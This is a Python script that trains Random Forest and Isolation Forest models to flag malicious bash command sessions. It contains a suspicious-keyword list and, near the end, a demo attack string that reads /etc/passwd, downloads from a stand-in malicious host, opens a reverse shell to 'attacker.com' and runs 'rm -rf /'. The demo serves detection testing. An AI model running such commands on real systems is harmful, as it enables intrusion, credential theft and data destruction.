import pandas as pd
import numpy as np
import os

from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.ensemble import IsolationForest, RandomForestClassifier
from sklearn.metrics import confusion_matrix, classification_report
from sklearn.model_selection import train_test_split
from scipy.sparse import hstack

# -------------------------------
# LOAD DATA
# -------------------------------

df = pd.read_csv("bash_dataset.csv")

# -------------------------------
# LOAD REAL DATA (OPTIONAL)
# -------------------------------

real_commands = []
folder_path = "1.commands"   # change if needed

if os.path.exists(folder_path):
    for file in os.listdir(folder_path):
        file_path = os.path.join(folder_path, file)
        
        try:
            with open(file_path, "r", errors="ignore") as f:
                for line in f:
                    cmd = line.strip()
                    if cmd:
                        real_commands.append(cmd)
        except:
            continue

# Convert real data into sessions
def create_sessions(commands, size=10):
    sessions = []
    for i in range(0, len(commands), size):
        chunk = commands[i:i+size]
        if len(chunk) == size:
            sessions.append(" ".join(chunk))
    return sessions

if len(real_commands) > 0:
    real_sessions = create_sessions(real_commands)
    real_df = pd.DataFrame({
        "commands": real_sessions,
        "label": 0
    })
    df = pd.concat([df, real_df], ignore_index=True)

print("Total dataset size:", len(df))

# -------------------------------
# NLP FEATURES
# -------------------------------

vectorizer = TfidfVectorizer(max_features=3000, ngram_range=(1,2))
X_text = vectorizer.fit_transform(df["commands"])

# -------------------------------
# EXTRA FEATURES
# -------------------------------

def extra_features(text):
    return {
        "length": len(text),
        "command_count": len(text.split()),
        "suspicious_count": sum(text.count(k) for k in ["wget", "nc", "chmod", "passwd", "curl"]),
        "rare_ratio": text.count("nc") / (len(text.split()) + 1)
    }

extra = df["commands"].apply(extra_features).apply(pd.Series)

# Combine features
X = hstack([X_text, extra.values]).tocsr()
y = df["label"]

# -------------------------------
# TRAIN-TEST SPLIT
# -------------------------------

X_train, X_test, y_train, y_test = train_test_split(
    X, y, test_size=0.2, random_state=42
)

# -------------------------------
# RANDOM FOREST (MAIN MODEL)
# -------------------------------

rf = RandomForestClassifier(n_estimators=150)
rf.fit(X_train, y_train)

y_pred = rf.predict(X_test)

print("\n--- RANDOM FOREST RESULTS ---\n")
print(classification_report(y_test, y_pred))

# -------------------------------
# CONFUSION MATRIX
# -------------------------------

cm = confusion_matrix(y_test, y_pred)
print("Confusion Matrix:\n", cm)

# -------------------------------
# ISOLATION FOREST (COMPARISON)
# -------------------------------

iso = IsolationForest(contamination=0.3)
iso.fit(X_train)

iso_preds = iso.predict(X_test)
iso_preds = [1 if x == -1 else 0 for x in iso_preds]

print("\n--- ISOLATION FOREST RESULTS ---\n")
print(classification_report(y_test, iso_preds))

# -------------------------------
# KEYWORDS
# -------------------------------

feature_names = vectorizer.get_feature_names_out()
tfidf_means = X_text.mean(axis=0).A1
top_indices = np.argsort(tfidf_means)[-10:]

print("\nTop Important Keywords:\n")
for i in top_indices:
    print(feature_names[i])

# -------------------------------
# EXPLANATION SYSTEM
# -------------------------------

def explain_session(command_text):
    reasons = []
    
    words = command_text.split()
    suspicious = ["nc", "wget", "curl", "chmod", "passwd", "rm"]
    
    detected = [w for w in words if any(s in w for s in suspicious)]
    
    if detected:
        reasons.append(f"suspicious commands: {', '.join(set(detected))}")
    
    if len(words) > 12:
        reasons.append("long session behavior")
    
    if "nc" in command_text and "wget" in command_text:
        reasons.append("network + download combination")
    
    if not reasons:
        return "Normal behavior"
    
    return "Flagged because: " + "; ".join(reasons)

# -------------------------------
# SAMPLE OUTPUT (FIXED ERROR)
# -------------------------------

print("\n--- SAMPLE OUTPUT ---\n")

for i in range(5):
    print("Session:", df["commands"][i])
    print("Actual:", "Attack" if df["label"][i] == 1 else "Normal")
    
    pred = rf.predict(X[i:i+1])[0]   # ✅ FIXED
    
    print("Prediction:", "Anomaly" if pred == 1 else "Normal")
    print("Explanation:", explain_session(df["commands"][i]))
    print("-" * 60)

# -------------------------------
# DEMO ATTACK
# -------------------------------

print("\n--- FINAL DEMO OUTPUT ---\n")

demo_session = "cd ls whoami cat /etc/passwd wget http://malicious.com nc -e /bin/sh attacker.com rm -rf /"

vec = vectorizer.transform([demo_session])

extra_demo = pd.DataFrame([{
    "length": len(demo_session),
    "command_count": len(demo_session.split()),
    "suspicious_count": sum(demo_session.count(k) for k in ["wget", "nc", "chmod", "passwd", "curl"]),
    "rare_ratio": demo_session.count("nc") / (len(demo_session.split()) + 1)
}])

X_demo = hstack([vec, extra_demo.values])

pred = rf.predict(X_demo)[0]

print("Session:", demo_session)
print("Prediction:", "Anomaly" if pred == 1 else "Normal")
print("Explanation:", explain_session(demo_session))